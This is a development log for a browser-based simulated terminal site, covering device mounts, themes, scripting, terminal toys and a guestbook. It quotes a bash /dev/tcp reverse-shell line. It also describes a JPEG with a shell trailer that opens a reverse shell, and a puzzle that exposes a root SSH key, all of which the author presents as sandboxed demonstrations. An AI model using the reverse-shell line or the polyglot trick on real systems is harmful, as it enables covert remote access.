Development Log
===============

A record of how this machine was built, newest first. Each entry says what was
done, why it was done that way, and what it left behind.

2026-11-29  One session: devices, music, a theme as data, scripts
-----------------------------------------------------------------

**The mount layer.** `mount` used to print `/proc/mounts`, a read-only table. It
now has the other half: a device can be attached and detached, and the table is
derived from what is attached, so `mount`, `df` and `cat /proc/mounts` still
agree without anyone keeping them in step. Device state hangs off `Runtime` and
is forgotten on reload — two tabs are two machines, and that has not changed.

**/dev is synthetic.** It stores no bytes. It answers two questions: which names
are in a directory, and what one node says. `cat /dev/style` is its manual.
`/dev/null` is the one node with real device behaviour: reads empty, swallows
writes, never lands in the overlay.

**A speaker.** `mount speaker` plays `site.bgm` at volume 10, on repeat, loaded
on demand. Arriving at the page is silent by design: the `<audio>` element is
created inside `play()` with `preload='none'`, so nothing is fetched until the
command is typed. A test guards it — run `index`, `ls`, `cat /dev/speaker` and
`mount -l`, and the fake host must not be called once.

**A theme became data.** A theme used to be a stylesheet. It is now a table of
values: `app.css` is the skeleton and reads about fifty custom properties, and
`<name>.theme` supplies those names and nothing else — no selectors. The
vocabulary lives in `core/style/theme.ts` with the parser, so the build and the
browser validate with one rule set. Rules that are not values — a band, a weave,
a struck name — stay in `<name>.css`. Values are data; rules are a stylesheet.

**The interface can be changed by a command.** `style set --bg=#fafafa` changes
one element, `style get` reads it back, `style dump > mine.theme` saves it, and
`mount style mine.theme` wears it again. That round trip exists because the
theme is already a table.

**Scripts.** `sh` and `source` are new: every line of a file goes through the
same interpreter a typed line does, so a script and a keypress cannot behave
differently. `sh` leaves no definitions behind, like a subshell; `source` keeps
them. A file on PATH that starts with `#!` runs by its bare name, so
`/usr/local/bin/tour` is just `tour`. Positional parameters, `-x` and `-e` are
there.

**A path for a visitor.** A stranger used to log in to an empty home and one
sentence pointing at `/var/guestbook`. Now `/etc/skel` lays a guide into every
new home: this directory is yours, here is how to leave a note, and `cd ../owner`
takes you to my things. The guestbook is no longer a place to find; it is where
you are standing. `/home/ada` became 0755 so a visitor can walk in and say hello.

**Two small tools.** `banner` sets a word in a five-row block font; `anim` wraps
text in OSC 5522 so the page performs the reveal. The animation is not a loop
with a sleep: this shell prints a command's whole output at once, so timing has
to come from the renderer, which is what that protocol is for.

**Images in Markdown.** The renderer only knew links. `![alt](path)` now resolves
to a binary node in the filesystem, and only paths inside this site are allowed —
an off-site URL is dropped and never requested. The nine Mahjong screenshots
display because of it.

**Small repairs along the way.** `printf` learned widths (`%6s`, `%-6d`), `$0`
is the script's own name, `ls /` shows `/dev`, and `frame` measures wide
characters as two cells.

2026-11-28  Permissions, POSIX, and one easter egg
--------------------------------------------------

Made "who may read" real: owner / group / other, `x` on every parent, sticky
limits deletion only, setuid swaps the effective uid at exec. `/etc/caps` lets one
account hold one power without becoming root. `/etc/perm` is build-time metadata:
a static build stores bytes, so ownership has to be computed while packaging.

Then an egg that can be verified: an http service running as root, and a guestbook
note saying a key is on the wire. `ss`, `curl` and `ssh` could all confirm the
sentence. That egg stays — it is a story, and it is the one place where "the mode
bits are real, but they are not access control" can be demonstrated.

2026-11-29  A small box of toys
-------------------------------

A day later, a box of the things that have actually been passed around
terminals for decades joined the puzzle, which stayed exactly where it was:

    fortune | cowsay
    fortune | cowsay | lolcat

`cowsay`, `cowthink`, `fortune`, `lolcat`, plus `sl`, `yes`, `rev`, `cal`,
`matrix`, `hollywood`, `apt-get moo`, and the `make me a sandwich` /
`sudo make me a sandwich` pair.

A day later three more arrived, all of them old:

    figlet -w 60 -c hello     set a word in a typeface
    fortune | figlet          a proverb, set large
    aafire                    a fire, burning in characters

`figlet` reads real `.flf` — the format figlet has used since 1991 — so a font
from `/usr/share/figlet` on your own machine drops in unchanged, and `cat` on one
shows the letters themselves. `aafire` is aalib's fire: the bottom row holds the
heat, each row up loses a random amount of it, and the flames drift a column
sideways, which is why they wave. It has no loop and no clock — one command's
output is one string — so it hands back a filmstrip of frames, revealed a line at
a time, and `-s` lets the same fire be replayed.

`lolcat` was filled in at the same time: `-f` for how fast the colour moves, `-S`
for the offset between lines, `-p` for the bright half of the palette, `-i` to
invert it, and files instead of only a pipe.

2026-11-29  A connection between two panes
------------------------------------------

Someone asked whether this terminal could run

    bash -i >& /dev/tcp/192.168.1.102/7777 0>&1

The honest answer is no, and it is worth saying why: that line needs a process
that survives in the background, a file descriptor that reads and writes, and a
socket. This machine has none of the three, so the original spelling fails in
three separate places rather than one vague way.

But the *shape* can be reproduced, and now is. `Runtime` carries a table of
ports; a connection is two mailboxes; `nc -l 7777` holds the listening end and a
`> /dev/tcp/127.0.0.1/7777` redirect holds the other. Bytes really cross between
the two panes of one page, and `ss` lists the port while it is held.

Three deliberate limits:

- `0>&1` is a flag, not a faked descriptor. It only means something when fd 1 is
  a socket, and says so when it is not.
- `sh -i` spawns nothing. It is the same pane, blocked on a mailbox, running
  what arrives through `reexec`. `ps` shows no second shell because there is no
  second shell.
- Hostnames are ignored. There is no route out of this page, and pretending
  otherwise would be the one dishonest thing a terminal could do.

The interesting part is how much it shares with the puzzle: `curl` reads
`/root/backup/id_rsa` because it reads as root, and `sh -i` hands a shell away
because two panes share one table. Neither is a hole; both are the same port
design, opened twice.

2026-11-29  A picture that runs
-------------------------------

Ada's photograph (`Otis Steel Company.jpg`) now has a script after its tail.

    tiv '../ada/Otis Steel Company.jpg'    # draws it; runs not a byte
    sh  '../ada/Otis Steel Company.jpg'    # draws nothing; runs the trailer

The reason is not a metaphor. A JPEG ends at `FF D9`, and a decoder stops there;
the bytes after it are noise to the decoder and text to a shell. One file, two
readers, no interference. That is a real polyglot, and this one is now part of
the machine.

`tiv` puts two pixel rows in one cell with `▀`: the foreground paints the top
half, the background the bottom half. Truecolour went into the ANSI parser for
this, because sixteen slots cannot name the colour of a pixel. The decoding is
the page's (a `Host.image` port; canvas, then read the pixels back), so the shell
only lays out and prints — which means a real terminal says it cannot draw rather
than spilling escape codes nobody can read.

Three things had to be this way: the trailer is found at build time, because the
browser never sees a shipped binary's bytes, and an uploaded picture is scanned
in `writeBinary` by decoding its base64; `tiv` never executes, and only adds a
line when it notices a `script`; and execution resolves a name with a slash as a
path, because "command not found" about a file in plain sight is the least useful
answer there is.

Running it prints a title, an explanation, then
`sh -i >& /dev/tcp/127.0.0.1/7777 0>&1`. With nobody listening that is a
connection refused; with `nc -l 7777` in another pane it is a working shell.

This is the one place in the machine where the same bytes are two things. A file
can be shown and also run, and the difference is not in the file — it is in what
the reader believes they are looking at.

Three things were kept on purpose:

**Content is still files.** The cows live in `/usr/share/cowsay/*.cow` and the
proverbs in `/usr/share/fortune/*.fortune`, one entry per block separated by `%`.
`cowsay -l` scans the directory, so dropping a `my.cow` in adds a cow with no
code change and no rebuild. `cat /usr/share/fortune/tao.fortune` tells a reader
where a quote came from.

**Bubbles are measured in cells.** A Chinese character is two cells, so a bubble
of Chinese has to be a rectangle, not a sawtooth. `cowsay` wraps with the same
`displayWidth` that `ls` and `index` use, which is why `fortune 0 | cowsay`
comes out square.

**The toys do not pretend to be programs.** There is no process, no clock and no
signal here, so `sl` is a strip of three frames rather than a moving train,
`matrix` is one frame, and `yes` stops at twenty lines and says why. An honest
`man` page beats a fake `sleep`; the line in `yes` about nothing being able to
interrupt it is a direct consequence of the architecture.

Along the way the two copies of the "which extensions are text" list became one
(`kernel/formats.ts`): the browser and the CLI each had their own, so a new
format like `.cow` would have been text in one and binary in the other.

2026-11-26  SpecGate: writing the design down
---------------------------------------------

The project is split into intent / spec / decision table / const / tests / gates /
UML. Every invariant binds to exactly one check; every gate ships a negative test.
Nine gates sit at six placements: save, pre-commit, pr, merge, release, runtime.
The document gates run from `npm run gate`, and `local/tests` holds the gates'
own negative tests.

The other half of that work was a split: `packages/core` does not import
`packages/web`, and touches no `window`, `document` or `indexedDB`. Platform
abilities arrive through three ports — `Runtime`, `Host`, `Store`. That discipline
is what later made the CLI possible: one kernel, a real terminal.

2026-11-24  Typing, themes, panes
---------------------------------

The greeting types itself, and the mechanism is an OSC 5522 marker in the output,
not a front-end timer: a command returns text, and the screen decides how to show
it. Pauses follow punctuation, a long paragraph compresses under 1.5 seconds, and
any key finishes it.

Themes became "one name, one file": `style 0`, `style 1`, and `style auto` hands
the choice back to the browser's light/dark preference. The dark one is cut in
African textile: warm charcoal ground, Kente gold and orange, a woven hairline
grid, a band across the top. Every bit of depth is a hard offset block; there is
no blur and no gradient.

Panes are tmux habits after `Ctrl-b`: `%` splits left/right, `"` up/down, `x`
closes, `c` opens a window. The layout is a tree, and no command draws a pixel.

2026-11-20  Guestbook
---------------------

`scp` uploads, `vim` writes a note, and `mail` behaves like a git staging area:
`mail add .` stages text, `mail push` POSTs to the one address in `site.ts`.
There are no anonymous letters — `mail push` refuses without a reply address. The
note stays in the browser and is never published.

2026-11-18  A log system, and functions
---------------------------------------

One `about.log` per project, sectioned by brackets: `[Link]`,
`[Application scenarios]`, `[effectiveness]`, `[advantage]`, `[method]`. It is
both content and the data behind a listing, so an introduction cannot drift away
from the directory it describes.

`name() { ... }` defines a function on one line, with `$1..$9`, `$#` and `$@`, and
it can call other functions and pipelines. Recursion stops at six, fan-out at 200
commands — one mistake should not flood the screen.

2026-11-11  Published
---------------------

The first build: `content/` is the disk, `packages/core` is the kernel,
`packages/web` is the display. `index` prints a map whose every row is clickable,
and `ls` / `cat` open pages. Any name and any password can log in; `root` is the
one account that keeps its password.

---

Reading it yourself
-------------------

  git log --oneline               the commit history
  ls /home/owner/works/projects   one directory and one about.log per project
  cat /var/log/auth.log           this machine's own log
  cat ../ada/hello.log            someone else's log, and where the loose end starts
